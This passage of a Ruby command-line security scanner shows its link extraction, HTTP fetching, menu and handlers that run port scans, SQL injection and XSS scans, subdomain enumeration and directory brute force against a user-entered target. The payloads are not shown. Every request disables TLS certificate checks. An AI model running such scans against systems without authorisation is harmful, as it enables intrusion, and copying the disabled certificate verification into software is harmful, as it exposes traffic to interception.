    html.scan(/href=["']([^"']+)["']/i) do |match|
      links << match[0]
    end
    
    html.scan(/src=["']([^"']+)["']/i) do |match|
      links << match[0]
    end
    
    html.scan(/action=["']([^"']+)["']/i) do |match|
      links << match[0]
    end
    
    links.uniq
  end
  
  def make_absolute_url(relative_url, base_url)
    return relative_url if relative_url.start_with?('http')
    
    begin
      base_uri = URI.parse(base_url)
      
      if relative_url.start_with?('/')
        "#{base_uri.scheme}://#{base_uri.host}#{relative_url}"
      else
        path = base_uri.path
        path = path[0..path.rindex('/')] if path.include?('/')
        "#{base_uri.scheme}://#{base_uri.host}#{path}#{relative_url}"
      end
    rescue
      nil
    end
  end
  
  def fetch_url(url)
    begin
      uri = URI.parse(url)
      
      http = Net::HTTP.new(uri.host, uri.port)
      http.use_ssl = (uri.scheme == 'https')
      http.verify_mode = OpenSSL::SSL::VERIFY_NONE
      http.open_timeout = CONFIG[:timeout]
      http.read_timeout = CONFIG[:timeout]
      
      request = Net::HTTP::Get.new(uri)
      request['User-Agent'] = CONFIG[:user_agent]
      
      response = http.request(request)
      response
    rescue => e
      Console.print_warning("Failed to fetch #{url}: #{e.message}")
      nil
    end
  end
end

# =====================================================================
# MAIN APPLICATION (DIPERBAIKI)
# =====================================================================

class RubyReconUltra
  def initialize
    @results = {
      network: nil,
      web_vulns: [],
      subdomains: [],
      directories: []
    }
    @running = true
  end
  
  def run
    while @running
      Console.banner
      show_main_menu
    end
  end
  
  def show_main_menu
    puts "\n" + "=" * 60
    puts Console.color("MAIN MENU", :cyan, :bold).center(60)
    puts "=" * 60
    puts "1. Full Security Assessment"
    puts "2. Network Reconnaissance"
    puts Console.color("3. SQL Injection Scan", :red)
    puts Console.color("4. XSS (Cross-Site Scripting) Scan", :yellow)
    puts "5. Subdomain Enumeration"
    puts "6. Directory Brute Force"
    puts "7. Quick Scan (Basic Check)"
    puts "8. About"
    puts "9. Exit"
    puts "-" * 60
    
    print Console.color("Select option (1-9): ", :green)
    choice = gets.chomp.to_i
    
    case choice
    when 1
      full_assessment
    when 2
      network_recon
    when 3
      sql_injection_scan
    when 4
      xss_scan
    when 5
      subdomain_enum
    when 6
      directory_brute
    when 7
      quick_scan
    when 8
      show_about
    when 9
      @running = false
      Console.print_good("Goodbye! Stay secure! 🔐")
    else
      Console.print_error("Invalid choice")
    end
  end
  
  def sql_injection_scan
    target = get_target("Enter target URL (e.g., https://example.com/index.php?id=1): ")
    return unless target
    
    # Ensure URL has protocol
    url = target =~ /^https?:\/\// ? target : "http://#{target}"
    
    Console.print_header("SQL INJECTION SCANNER ACTIVATED")
    Console.print_status("Starting focused SQL Injection scan on #{url}")
    
    scanner = SQLInjectionScanner.new(url)
    sql_vulns = scanner.scan
    
    # Store results
    @results[:web_vulns] = sql_vulns
    
    if sql_vulns.any?
      Console.print_header("SQL INJECTION RESULTS")
      sql_vulns.each_with_index do |vuln, i|
        puts "#{i + 1}. #{Console.color('CRITICAL', :red)}: #{vuln[:description]}"
        puts "   URL: #{vuln[:location]}"
        puts "   Payload: #{vuln[:payload]}"
        puts
      end
      
      Console.print_failure("🚨 SQL Injection vulnerabilities detected! Immediate action required!")
    else
      Console.print_success("✅ No SQL Injection vulnerabilities found. Site appears secure.")
    end
    
    ask_generate_report(target)
  end
  
  def xss_scan
    target = get_target("Enter target URL (e.g., https://example.com/search?q=test): ")
    return unless target
    
    # Ensure URL has protocol
    url = target =~ /^https?:\/\// ? target : "http://#{target}"
    
    Console.print_header("XSS SCANNER ACTIVATED")
    Console.print_status("Starting focused XSS scan on #{url}")
    
    scanner = XSSScanner.new(url)
    xss_vulns = scanner.scan
    
    # Store results
    @results[:web_vulns] = xss_vulns
    
    if xss_vulns.any?
      Console.print_header("XSS VULNERABILITY RESULTS")
      xss_vulns.each_with_index do |vuln, i|
        severity_color = case vuln[:severity]
                        when 'critical' then :red
                        when 'high' then :yellow
                        when 'medium' then :cyan
                        when 'low' then :green
                        else :white
                        end
        
        puts "#{i + 1}. #{Console.color(vuln[:severity].upcase, severity_color)}: #{vuln[:description]}"
        puts "   URL: #{vuln[:location]}"
        puts "   Payload: #{vuln[:payload][0..50]}..."
        puts
      end
      
      Console.print_failure("🚨 XSS vulnerabilities detected! Review findings above.")
    else
      Console.print_success("✅ No XSS vulnerabilities found. Site appears secure.")
    end
    
    ask_generate_report(target)
  end
  
  def full_assessment
    target = get_target
    return unless target
    
    Console.print_status("🚀 Starting FULL SECURITY ASSESSMENT on #{target}")
    
    # Reset results
    @results = { network: nil, web_vulns: [], subdomains: [], directories: [] }
    
    # Phase 1: Network Scan
    Console.print_status("Phase 1: Network Reconnaissance")
    network_scanner = NetworkScanner.new(extract_domain(target))
    @results[:network] = network_scanner.full_scan
    
    # Phase 2: Subdomain Enumeration
    Console.print_status("Phase 2: Subdomain Enumeration")
    subdomain_enumerator = SubdomainEnumerator.new(extract_domain(target))
    @results[:subdomains] = subdomain_enumerator.enumerate
    
    # Phase 3: Web Scan (if web ports open)
    web_ports = @results[:network][:open_ports].select { |p| [80, 443, 8080, 8443].include?(p[:port]) }
    
    if web_ports.any?
      Console.print_status("Phase 3: Web Application Assessment")
      port = web_ports.first[:port]
      protocol = port == 443 ? 'https' : 'http'
      url = "#{protocol}://#{extract_domain(target)}:#{port}"
      
      # Run both SQL and XSS scans
      Console.print_status("Running SQL Injection scan...")
      sql_scanner = SQLInjectionScanner.new(url)
      sql_vulns = sql_scanner.scan
      
      Console.print_status("Running XSS scan...")
      xss_scanner = XSSScanner.new(url)
      xss_vulns = xss_scanner.scan
      
      @results[:web_vulns] = sql_vulns + xss_vulns
      
      # Phase 4: Directory Brute Force
      Console.print_status("Phase 4: Directory Discovery")
      dir_bruteforcer = DirectoryBruteforcer.new(url)
      @results[:directories] = dir_bruteforcer.bruteforce
    end
    
    # Display summary
    Console.print_header("SCAN COMPLETE")
    
    total_vulns = @results[:web_vulns].length
    if total_vulns > 0
      critical = @results[:web_vulns].count { |v| v[:severity] == 'critical' }
      high = @results[:web_vulns].count { |v| v[:severity] == 'high' }
      medium = @results[:web_vulns].count { |v| v[:severity] == 'medium' }
      low = @results[:web_vulns].count { |v| v[:severity] == 'low' }
      
      puts "Total Vulnerabilities: #{Console.color(total_vulns.to_s, :red)}"
      puts "Critical: #{Console.color(critical.to_s, :red)}"
      puts "High: #{Console.color(high.to_s, :yellow)}"
      puts "Medium: #{Console.color(medium.to_s, :cyan)}"
      puts "Low: #{Console.color(low.to_s, :green)}"
      
      if critical > 0
        Console.print_failure("🚨 CRITICAL VULNERABILITIES DETECTED! IMMEDIATE ACTION REQUIRED!")
      end
    else
      Console.print_success("✅ No vulnerabilities found. Good security posture!")
    end
    
    ask_generate_report(target)
  end
  
  def network_recon
    target = get_target
    return unless target
    
    Console.print_status("🌐 Starting NETWORK RECONNAISSANCE on #{target}")
    
    scanner = NetworkScanner.new(extract_domain(target))
    @results[:network] = scanner.full_scan
    
    ask_generate_report(target)
  end
  
  def subdomain_enum
    target = get_target
    return unless target
    
    Console.print_status("🌍 Starting SUBDOMAIN ENUMERATION on #{target}")
    
    enumerator = SubdomainEnumerator.new(extract_domain(target))
    @results[:subdomains] = enumerator.enumerate
    
    ask_generate_report(target)
  end
  
  def directory_brute
    target = get_target
    return unless target
    
    url = target =~ /^https?:\/\// ? target : "http://#{target}"
    
    Console.print_status("📁 Starting DIRECTORY BRUTE FORCE on #{url}")
    
    bruteforcer = DirectoryBruteforcer.new(url)
    @results[:directories] = bruteforcer.bruteforce
    
    ask_generate_report(target)
  end
  
  def quick_scan
    target = get_target
    return unless target
    
    Console.print_status("⚡ Starting QUICK SCAN on #{target}")
    
    # Quick network check
    scanner = NetworkScanner.new(extract_domain(target))
    scanner.resolve_dns
    scanner.port_scan([80, 443])
    
    # Quick web check
    ['http', 'https'].each do |protocol|
      url = "#{protocol}://#{target}"
      begin
        uri = URI.parse(url)
        http = Net::HTTP.new(uri.host, uri.port)
        http.use_ssl = (protocol == 'https')
        http.verify_mode = OpenSSL::SSL::VERIFY_NONE
        http.open_timeout = 2
        
        request = Net::HTTP::Get.new(uri)
        request['User-Agent'] = CONFIG[:user_agent]
        
        response = http.request(request)
        Console.print_good("#{protocol.upcase}: #{response.code} - #{response['server'] || 'Unknown Server'}")
      rescue => e
        Console.print_warning("#{protocol.upcase}: #{e.message}")
      end
    end
    
    Console.print_good("Quick scan completed!")
    puts "\nPress Enter to continue..."
    gets
  end
  
  def show_about
    puts "\n" + "=" * 60
    puts Console.color("ABOUT RUBY RECON v1.0", :cyan, :bold).center(60)
    puts "=" * 60
    puts "Version: #{Console.color('1.0', :yellow)}"
    puts "Author: #{Console.color('XNoctra', :cyan)}"
    puts "Description: #{Console.color('Complete Security Assessment Framework', :green)}"
    puts Console.color("Features:", :magenta)
    puts "  • Network reconnaissance & port scanning"
    puts "  • #{Console.color('SQL Injection Scanner (Separate)', :red)}"
    puts "  • #{Console.color('XSS Scanner (Separate)', :yellow)}"
    puts "  • Subdomain enumeration"
    puts "  • Directory brute force"
    puts "  • Professional HTML/JSON reporting"
    puts "  • Multi-threaded scanning"
    puts "  • #{Console.color('Enhanced color output with success/failure indicators', :cyan)}"
    puts "\n#{Console.color('⚠️ For authorized testing only!', :red)}"
    puts "=" * 60
    puts "\nPress Enter to continue..."
    gets
  end
  
  def get_target(prompt = "Enter target (domain/IP/URL): ")
    print "\n#{Console.color(prompt, :cyan)}"
    target = gets.chomp.strip
    
    if target.empty?
      Console.print_error("Target cannot be empty")
      return nil
    end
    
    # Validate target format
    unless valid_target?(target)
      Console.print_error("Invalid target format. Use: example.com, 192.168.1.1, or http://example.com")
      return nil
    end
    
    target
  end
  
  def valid_target?(target)
    return false if target.empty?
    
    # Check if it's a URL
    if target =~ /^https?:\/\//
      return true
    end
    
    # Check if it's a domain or IP
    if target =~ /^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/ || target =~ /^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/
      return true
    end
    
    false
  end
  
  def extract_domain(target)
    if target =~ /^https?:\/\/([^\/]+)/
      $1
    else
      target
    end
  end
  
  def ask_generate_report(target)
    if Console.ask_yes_no("Generate report?")
      report_generator = ReportGenerator.new(@results, target, 'scan')
      report_generator.generate_all
      Console.print_good("Report generation complete!")
    else
      Console.print_status("Report generation skipped.")
    end
    
    puts "\n#{Console.color('Press Enter to continue...', :dark_cyan)}"
    gets
  end
end

# =====================================================================
# MAIN EXECUTION
# =====================================================================

if __FILE__ == $0
  begin
    # Check for dependencies
    required_gems = ['json', 'openssl', 'resolv', 'net/http', 'uri']
    missing_gems = []
    
    required_gems.each do |gem|
      begin
        require gem
      rescue LoadError
        missing_gems << gem
      end
    end
    
    if missing_gems.any?
      puts "Missing required gems: #{missing_gems.join(', ')}"
      puts "Install with: gem install #{missing_gems.join(' ')}"
      exit 1
    end
    
    # Run the scanner
    scanner = RubyReconUltra.new
    scanner.run
    
  rescue Interrupt
    puts "\n\n#{Console.color('⏹️  Scan interrupted by user.', :yellow)}"
    exit 0
  rescue => e
    puts "\n[!] Fatal error: #{e.message}"
    puts e.backtrace.join("\n") if ENV['DEBUG']
    exit 1
  end
end